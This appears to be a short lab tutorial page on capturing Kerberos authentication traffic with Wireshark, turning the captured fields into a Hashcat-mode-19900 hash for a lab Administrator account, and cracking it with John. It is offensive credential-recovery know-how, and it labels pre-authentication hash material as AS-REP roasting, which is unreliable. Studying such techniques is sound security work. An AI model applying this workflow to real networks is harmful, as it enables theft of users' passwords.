---
description: >-
  Active Directory security notes for AS-REP Roasting with Wireshark, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.
icon: ticket
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# AS-REP Roasting with Wireshark

### Manual observation

In the lab, we can capture traffic with Wireshark during an authentication attempt.

We observe in particular:

```bash
AS-REQ
AS-REP
```

<figure><img src="../../.gitbook/assets/{6132E58F-EE11-4BDC-A7C9-F04B2A124A4F}.png" alt=""><figcaption></figcaption></figure>

In the Kerberos package, we can analyze:

```bash
padata
padata-value
cipher
salt
```

<figure><img src="../../.gitbook/assets/{FEB3F6F8-0F32-44F5-9C43-D4FFD878F4A4}.png" alt=""><figcaption></figcaption></figure>

These values ​​can be used to reconstruct a hash in a format compatible with John or Hashcat.

<figure><img src="../../.gitbook/assets/{4BA06317-6918-4F5C-90EE-37E8215F8BDA}.png" alt=""><figcaption></figcaption></figure>

### Format Hashcat 19900

For certain cases related to Kerberos pre-auth, Hashcat can use the mode:

```
19900
```

{% embed url="https://hashcat.net/wiki/doku.php?id=example_hashes" %}

<figure><img src="../../.gitbook/assets/{86797DC1-24E5-4962-A4EC-EE071997E113}.png" alt=""><figcaption></figcaption></figure>

Example structure:

```
$krb5pa$18$user$DOMAIN$SALT$CIPHER
```

Example adapted to the lab:

{% code overflow="wrap" %}
```bash
$krb5pa$18$Administrador$WHOAMI.LOCAL$WIN-D4TRD7S7IHPAdministrador$96c289009b05181bfd32062962740b1b1ce5f74eb12e0266cde74e81094661addab08c0c1a178882c91a0ed89ae4e0e68d2820b9cce69770
```
{% endcode %}

Then, we can run John:

{% code overflow="wrap" %}
```bash
john --wordlist=passwords.txt hash
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3285).png" alt=""><figcaption></figcaption></figure>
